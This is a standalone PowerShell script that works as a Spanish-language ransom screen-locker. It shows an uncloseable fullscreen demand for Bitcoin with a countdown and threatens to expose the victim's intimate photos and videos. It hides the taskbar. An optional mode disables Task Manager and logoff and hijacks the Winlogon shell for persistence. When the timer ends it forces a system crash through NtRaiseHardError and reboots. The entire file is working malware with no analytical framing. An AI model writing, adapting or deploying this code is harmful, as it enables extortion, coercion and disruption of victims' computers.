$TOTAL=100
$HARD=0
$root="$env:APPDATA\MSCache"
New-Item -ItemType Directory -Force $root | Out-Null
if(Test-Path "$root\.blk"){
  $old=Get-Content "$root\.blk" -EA 0
  if($old -and (Get-Process -Id ([int]$old) -EA 0)){ exit }
}
Set-Content "$root\.blk" $PID
"$(Get-Date -f HH:mm:ss) bloqueo" | Add-Content "$env:TEMP\s.log"

Add-Type -AssemblyName System.Windows.Forms, System.Drawing
Add-Type -Namespace N -Name U -MemberDefinition '[DllImport("user32.dll")] public static extern IntPtr FindWindow(string c,string n); [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h,int c);'
Add-Type -Namespace N -Name E -MemberDefinition '[DllImport("ntdll.dll")] public static extern int RtlAdjustPrivilege(int p,bool e,bool c,out bool o); [DllImport("ntdll.dll")] public static extern int NtRaiseHardError(int s,int n,IntPtr u,IntPtr a,int v,out int r);'

function Die(){
  Set-Content "$root\.dead" "1"
  $o=$false
  [void][N.E]::RtlAdjustPrivilege(19,$true,$false,[ref]$o)
  $r=0
  [void][N.E]::NtRaiseHardError(-1073741288,0,[IntPtr]::Zero,[IntPtr]::Zero,6,[ref]$r)
  Start-Sleep 5
  shutdown /r /t 0
}

$tb=[N.U]::FindWindow("Shell_TrayWnd",$null)
if($tb -ne [IntPtr]::Zero){ [void][N.U]::ShowWindow($tb,0) }

$k="HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System"
if(-not(Test-Path $k)){ New-Item $k -Force | Out-Null }
$w2="HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
if(-not(Test-Path $w2)){ New-Item $w2 -Force | Out-Null }
if($HARD -eq 1){
  Set-ItemProperty $k -Name DisableTaskMgr -Value 1 -Type DWord
  Set-ItemProperty $k -Name DisableLockWorkstation -Value 1 -Type DWord
  Set-ItemProperty $k -Name NoLogoff -Value 1 -Type DWord
  Set-ItemProperty $w2 -Name Shell -Value "powershell -w hidden -ep bypass -f `"$root\b.ps1`""
}

$t0=0
if(Test-Path "$root\.t0"){ $t0=[int](Get-Content "$root\.t0" -EA 0) }
if(-not $t0){ $t0=[int][double]::Parse((Get-Date -UFormat %s)); Set-Content "$root\.t0" $t0 }

$min=[int][Math]::Ceiling($TOTAL/60)
$ini="{0:00}:{1:00}" -f [int][Math]::Floor($TOTAL/60),($TOTAL%60)

$f=New-Object Windows.Forms.Form
$f.FormBorderStyle='None'
$f.StartPosition='Manual'
$f.Bounds=[Windows.Forms.SystemInformation]::VirtualScreen
$f.TopMost=$true
$f.ShowInTaskbar=$false
$f.BackColor='Black'

$t=New-Object Windows.Forms.Label
$t.Dock='Fill'
$t.TextAlign='MiddleCenter'
$t.ForeColor='White'
$t.Font=(New-Object Drawing.Font('Segoe UI',15))
$t.Text="SISTEMA SECUESTRADO`n`nTu computadora y todos tus archivos están bajo nuestro control.`n`nTienes $min MINUTOS para pagar el rescate:"
$f.Controls.Add($t)

$p=New-Object Windows.Forms.Label
$p.AutoSize=$false
$p.Width=700
$p.Height=46
$p.TextAlign='MiddleCenter'
$p.ForeColor='Yellow'
$p.Font=(New-Object Drawing.Font('Segoe UI',22,[Drawing.FontStyle]::Bold))
$p.Text="0.2034 BTC   -   `$200,000 MXN"
$f.Controls.Add($p)

$a=New-Object Windows.Forms.TextBox
$a.ReadOnly=$true
$a.TextAlign='Center'
$a.BorderStyle='FixedSingle'
$a.BackColor='Black'
$a.ForeColor='Lime'
$a.Font=(New-Object Drawing.Font('Consolas',13))
$a.Width=620
$a.Height=34
$a.Text="bc1q7x4k2m9v3n8p5s6t1w0y2z4a6b8c0d2e4f6g8h"
$f.Controls.Add($a)

$b=New-Object Windows.Forms.Label
$b.AutoSize=$false
$b.Width=760
$b.Height=120
$b.TextAlign='MiddleCenter'
$b.ForeColor='White'
$b.Font=(New-Object Drawing.Font('Segoe UI',12))
$b.Text="Si el tiempo llega a cero:`n`n- Tus archivos, fotografias y videos intimos seran expuestos publicamente.`n- Tu informacion personal quedara al descubierto.`n- Tu computadora quedara completamente inutilizable.`n`nNo habra segundas oportunidades. No habra negociacion."
$f.Controls.Add($b)

$cd=New-Object Windows.Forms.Label
$cd.AutoSize=$false
$cd.Width=420
$cd.Height=70
$cd.TextAlign='MiddleCenter'
$cd.ForeColor='Red'
$cd.Font=(New-Object Drawing.Font('Consolas',40,[Drawing.FontStyle]::Bold))
$cd.Text=$ini
$f.Controls.Add($cd)

$c=New-Object Windows.Forms.Label
$c.AutoSize=$false
$c.Width=900
$c.Height=28
$c.TextAlign='MiddleCenter'
$c.ForeColor='Gray'
$c.Font=(New-Object Drawing.Font('Consolas',10))
$c.Text=""
$f.Controls.Add($c)

$f.Add_Shown({
  $w=$f.ClientSize.Width
  $h=$f.ClientSize.Height
  $t.Top=0
  $p.Left=[int](($w-$p.Width)/2); $p.Top=[int]($h*0.44)
  $a.Left=[int](($w-$a.Width)/2); $a.Top=[int]($h*0.54)
  $b.Left=[int](($w-$b.Width)/2); $b.Top=[int]($h*0.60)
  $cd.Left=[int](($w-$cd.Width)/2); $cd.Top=[int]($h*0.76)
  $c.Left=[int](($w-$c.Width)/2); $c.Top=[int]($h-40)
})

$f.Add_FormClosing({ param($s,$e) $e.Cancel=$true })

$tm=New-Object Windows.Forms.Timer
$tm.Interval=1000
$tm.Add_Tick({
  $f.TopMost=$false
  $f.TopMost=$true
  $now=[int][double]::Parse((Get-Date -UFormat %s))
  $left=$TOTAL-($now-$t0)
  if($left -le 0){ $cd.Text="00:00"; $tm.Stop(); Die(); return }
  $cd.Text="{0:00}:{1:00}" -f [int][Math]::Floor($left/60),($left%60)
  if($left -le 300){ $cd.ForeColor='OrangeRed' }
  $st=Get-Content "$root\.st" -Raw -EA 0
  if($st){ $c.Text=$st.Trim() }
})
$tm.Start()

[Windows.Forms.Application]::Run($f)
